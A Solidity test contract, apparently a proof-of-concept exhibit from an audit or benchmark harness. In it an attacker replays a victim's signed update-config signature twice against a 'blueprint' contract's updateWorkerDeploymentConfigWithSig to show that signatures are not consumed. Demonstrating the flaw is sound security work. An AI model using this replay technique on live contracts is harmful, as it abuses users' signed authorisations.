// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L04_r1 is ExhibitHarness {
    address internal alice;
    address internal attacker;
    bytes32 internal pid;
    bytes32 internal reqId;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";
    string internal constant UPDATED = "updated-config";
    string internal constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        attacker = vm.addr(0xB0B);
        _victim(alice);
        _attacker(attacker);

        // Admin enables mockToken as payment address; default create/update costs are 0.
        blueprint.addPaymentAddress(address(mockToken));

        pid = bytes32(uint256(0x1234));

        // Alice signs a deployment request; relayer creates the agent so deploymentOwners[reqId] = Alice.
        bytes memory depSig = _sign(pid, PROPOSAL, SERVER);
        vm.prank(attacker);
        reqId = blueprint.createAgentWithTokenWithSig(
            pid, PROPOSAL, address(0), SERVER, address(mockToken), depSig
        );

        // Worker picks up the request so status becomes Pickup (not Issued).
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);

        // Alice signs the update config digest.
        bytes memory updSig = _sign(pid, UPDATED, UPDATE_SERVER);

        // Attacker replays the identical signature twice; both must succeed if signature is not consumed.
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, updSig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, UPDATED, updSig
        );
        vm.stopPrank();

        assertTrue(true, "replay succeeded");
    }

    function _sign(bytes32 projectId_, string memory data, string memory server)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId_, data, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
